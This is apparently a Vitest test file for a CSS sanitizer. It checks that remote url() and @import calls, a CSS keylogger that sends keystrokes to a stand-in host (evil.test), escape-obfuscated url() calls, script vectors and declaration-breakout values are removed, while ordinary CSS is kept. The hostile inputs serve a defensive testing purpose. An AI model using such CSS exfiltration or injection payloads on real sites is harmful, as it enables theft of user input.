import { describe, expect, it } from "vitest";
import { sanitizeCss, sanitizeTokenVariable, sanitizeVariable } from "../../src/lib/sanitizeCss";

describe("sanitizeCss", () => {
  it("keeps ordinary CSS", () => {
    const css = "body { color: #111 !important; } .card:hover { box-shadow: 0 1px 2px rgba(0,0,0,.1); }";
    expect(sanitizeCss(css)).toBe(css);
  });

  it("removes @import and remote url()", () => {
    const out = sanitizeCss('@import url("https://evil.test/x.css"); body { background: url(https://evil.test/track.gif) }');
    expect(out).not.toContain("@import");
    expect(out).not.toContain("evil.test");
    expect(out).toContain("background: none");
  });

  it("blocks attribute-selector exfiltration (CSS keylogger)", () => {
    const out = sanitizeCss('input[value^="a"] { background-image: url("https://evil.test/?k=a"); }');
    expect(out).not.toContain("evil.test");
  });

  it("decodes escaped letters so obfuscated url( is still caught", () => {
    const out = sanitizeCss("a { background: \\75 rl(https://evil.test/x) }");
    expect(out).not.toContain("evil.test");
    const out2 = sanitizeCss("a { background: u\\rl(https://evil.test/x) }");
    expect(out2).not.toContain("evil.test");
  });

  it("keeps icon-font escapes and utility-class selector escapes", () => {
    expect(sanitizeCss('.i::before { content: "\\e900"; }')).toContain("\\e900");
    expect(sanitizeCss(".md\\:flex { display: flex }")).toContain(".md\\:flex");
  });

  it("removes script vectors", () => {
    const out = sanitizeCss("a { width: expression(alert(1)); behavior: url(x.htc); -moz-binding: url(x) } b { background: url(javascript:alert(1)) }</style><script>");
    expect(out).not.toMatch(/expression\(|behavior|moz-binding|javascript:|<\/style/i);
  });

  it("allows data: images, fragment refs and explicitly allowed origins", () => {
    expect(sanitizeCss("a{background:url(data:image/png;base64,AAAA)}")).toContain("data:image/png");
    expect(sanitizeCss("html{filter:url(#sl-cvd-protanopia)}")).toContain("url(#sl-cvd-protanopia)");
    const ds = sanitizeCss("@font-face{src:url(https://cdn.ds.test/f.woff2)} a{background:url(https://other.test/x.png)}", { allowedUrlOrigins: ["https://cdn.ds.test"] });
    expect(ds).toContain("https://cdn.ds.test/f.woff2");
    expect(ds).not.toContain("other.test");
  });

  it("caps length", () => {
    expect(sanitizeCss("a".repeat(100_000)).length).toBe(60_000);
  });
});

describe("variables", () => {
  it("namespaces design tokens under --sl-", () => {
    expect(sanitizeVariable("accent", "#ff0000")).toEqual({ name: "--sl-accent", value: "#ff0000" });
    expect(sanitizeVariable("--sl-space-2", "8px")).toEqual({ name: "--sl-space-2", value: "8px" });
  });
  it("rejects values that try to break out of the declaration", () => {
    expect(sanitizeVariable("x", "red; } body { display:none")?.value).not.toMatch(/[;{}]/);
    expect(sanitizeVariable("x", "url(https://evil.test)")?.value).toBe("none");
  });
  it("validates raw design-system token names", () => {
    expect(sanitizeTokenVariable("--color-brand", "#123456")).toEqual({ name: "--color-brand", value: "#123456" });
    expect(sanitizeTokenVariable("color; x", "#1")).toBeNull();
  });
});
